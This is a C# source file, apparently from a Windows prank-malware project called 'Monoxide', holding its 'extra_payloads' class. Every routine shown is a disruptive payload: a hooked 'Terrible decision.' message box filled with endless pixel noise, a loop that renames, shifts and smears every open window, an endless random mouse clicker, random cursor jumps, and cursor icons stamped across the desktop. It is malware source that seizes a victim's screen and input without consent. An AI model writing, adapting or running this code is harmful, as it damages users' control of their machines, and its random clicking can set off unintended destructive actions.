using System;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;

using static Monoxide.API;
using static Monoxide.main;
using static Monoxide.math;

namespace Monoxide
{
    public static class extra_payloads
    {
        public static string GetRandomPath(int nLength)
        {
            char[] szRandom = new char[nLength];

            for (int i = 0; i < nLength; i++)
            {
                szRandom[i] = (char)(Xorshift32() % (0x9FFF - 0x4E00 + 1) + 0x4E00);
            }

            return new string(szRandom);
        }

        private static bool MsgBoxRefreshWndProc(IntPtr hwnd, IntPtr lParam)
        {
            RedrawWindow(hwnd, IntPtr.Zero, IntPtr.Zero, RDW_ERASE | RDW_INVALIDATE);
            return true;
        }

        private static void MsgBoxCorruptionThread(object hwndMsgBox)
        {
            IntPtr hdcMsgBox;
            IntPtr hdcTempMsgBox;
            IntPtr hbmMsgBox;
            RECT rcMsgBox;
            int w;
            int h;

            GetWindowRect((IntPtr)hwndMsgBox, out rcMsgBox);
            w = rcMsgBox.right - rcMsgBox.left;
            h = rcMsgBox.bottom - rcMsgBox.top;

            BITMAPINFO bmi = new BITMAPINFO();
            bmi.biSize = Marshal.SizeOf(typeof(BITMAPINFO));
            bmi.biBitCount = 32;
            bmi.biPlanes = 1;
            bmi.biWidth = w;
            bmi.biHeight = h;

            IntPtr prgbPixels = Marshal.AllocHGlobal(w * h * Marshal.SizeOf(typeof(UInt32)));

            hdcMsgBox = GetDC((IntPtr)hwndMsgBox);
            hdcTempMsgBox = CreateCompatibleDC(hdcMsgBox);
            hbmMsgBox = CreateDIBSection(hdcMsgBox, ref bmi, 0, out prgbPixels, IntPtr.Zero, 0);
            SelectObject(hdcTempMsgBox, hbmMsgBox);

            for (; ; )
            {
                for (int i = 0; i < w * h; i++)
                {
                    Marshal.WriteInt32(prgbPixels, i * Marshal.SizeOf(typeof(UInt32)), (int)(Xorshift32() % 0x100) * 0x010101);
                }

                BitBlt(hdcMsgBox, 0, 0, w, h, hdcTempMsgBox, 0, 0, SRCCOPY);
                EnumChildWindows((IntPtr)hwndMsgBox, MsgBoxRefreshWndProc, IntPtr.Zero);
                Thread.Sleep(10);
            }
        }

        private static bool MsgBoxWndProc(IntPtr hwnd, IntPtr lParam)
        {
            EnableWindow(hwnd, false);
            SetWindowText(hwnd, "Terrible decision.");
            return true;
        }

        private static IntPtr MsgBoxHookProc(int nCode, IntPtr wParam, IntPtr lParam)
        {
            IntPtr hwndMsgBox;

            if (nCode == (int)CBTHookCodes.HCBT_ACTIVATE)
            {
                hwndMsgBox = wParam;

                ShowWindow(hwndMsgBox, (int)ShowWindowCommands.SW_SHOW);

                EnumChildWindows(hwndMsgBox, MsgBoxWndProc, IntPtr.Zero);

                new Thread(MsgBoxCorruptionThread).Start(hwndMsgBox);

                return IntPtr.Zero;
            }

            return CallNextHookEx(hMsgHook, nCode, wParam, lParam);
        }

        public static void MessageBoxThread()
        {
            HookProc hookProc = MsgBoxHookProc;
            hMsgHook = SetWindowsHookEx(HookType.WH_CBT, hookProc, IntPtr.Zero, GetCurrentThreadId());
            MessageBox.Show("Terrible decision.", "Terrible decision.", MessageBoxButtons.AbortRetryIgnore, MessageBoxIcon.Error);
            UnhookWindowsHookEx(hMsgHook);
            GC.KeepAlive(hookProc);
        }

        private static bool GlobalWndProc(IntPtr hwnd, bool lParam)
        {
            bool bParent;
            IntPtr hdc;
            RECT rcOriginal;
            int w;
            int h;

            Thread.Sleep(10);

            char[] szWndText = new char[256];
            for (int i = 0; i < 256; i++)
            {
                szWndText[i] = (char)((Xorshift32() % 256) + 1);
            }

            string wndText = new string(szWndText);

            SetWindowText(hwnd, wndText);

            GetWindowRect(hwnd, out rcOriginal);

            RECT rc = rcOriginal;

            rc.left += (int)(Xorshift32() % 3 - 1);
            rc.top += (int)(Xorshift32() % 3 - 1);
            rc.right += (int)(Xorshift32() % 3 - 1);
            rc.bottom += (int)(Xorshift32() % 3 - 1);

            w = rc.right - rc.left;
            h = rc.bottom - rc.top;

            MoveWindow(hwnd, rc.left, rc.top, w, h, true);

            hdc = GetDC(hwnd);

            if ((Xorshift32() % 2) != 0)
            {
                BitBlt(hdc, rc.left, rc.top, w, h, hdc, rcOriginal.left, rcOriginal.top, (Xorshift32() % 2) != 0 ? SRCAND : SRCPAINT);
            }
            else
            {
                w = rcOriginal.right - rcOriginal.left;
                h = rcOriginal.bottom - rcOriginal.top;
                StretchBlt(hdc, rcOriginal.left, rcOriginal.top, w, h, hdcDesktop, rcScrBounds.Left, rcScrBounds.Top,
                    rcScrBounds.Right - rcScrBounds.Left, rcScrBounds.Bottom - rcScrBounds.Top,
                    (Xorshift32() % 2) != 0 ? SRCAND : SRCPAINT);
            }

            ReleaseDC(hwnd, hdc);

            bParent = lParam;

            if (bParent)
            {
                EnumChildWindows(hwnd, GlobalWndProc, false);
            }

            return true;
        }

        public static void EnumGlobalWnd()
        {
            while (true)
                EnumWindows(GlobalWndProc, true);
        }

        public static void CursorClicker()
        {
            uint[,] ppdwClickEvents = new uint[2, 2]
           {
    { MOUSEEVENTF_LEFTDOWN,  MOUSEEVENTF_LEFTUP },
    { MOUSEEVENTF_RIGHTDOWN, MOUSEEVENTF_RIGHTUP }
};

            while (true)
            {
                int nIndex = (int)(Xorshift32() % 2);

                mouse_event(ppdwClickEvents[nIndex, 0], 0, 0, 0, UIntPtr.Zero);
                Thread.Sleep((int)(Xorshift32() % 51 + 50));

                mouse_event(ppdwClickEvents[nIndex, 1], 0, 0, 0, UIntPtr.Zero);
                Thread.Sleep((int)(Xorshift32() % 51 + 50));
            }
        }

        public static void CursorMess()
        {
            while (true)
            {
                Cursor.Position = new Point((int)(Xorshift32() % (rcScrBounds.Right - rcScrBounds.Left) - rcScrBounds.Left), (int)(Xorshift32() % (rcScrBounds.Bottom - rcScrBounds.Top) - rcScrBounds.Top));
                Thread.Sleep(1000);
            }
        }

        public static void CursorDraw()
        {
            Size cursorSize = SystemInformation.CursorSize;
            int curw = cursorSize.Width;
            int curh = cursorSize.Height;

            CURSORINFO curInf = new CURSORINFO();
            curInf.cbSize = Marshal.SizeOf(typeof(CURSORINFO));

            while (true)
            {
                GetCursorInfo(ref curInf);

                for (int i = 0; i < (int)(Xorshift32() % 5 + 1); i++)
                {
                    DrawIcon(hdcDesktop, (int)(Xorshift32() % (rcScrBounds.Right - rcScrBounds.Left - curw) - rcScrBounds.Left),
                        (int)(Xorshift32() % (rcScrBounds.Bottom - rcScrBounds.Top - curh) - rcScrBounds.Top), curInf.hCursor);
                }
                DestroyCursor(curInf.hCursor);
                Thread.Sleep((int)(Xorshift32() % 11));
            }
        }
    }
}
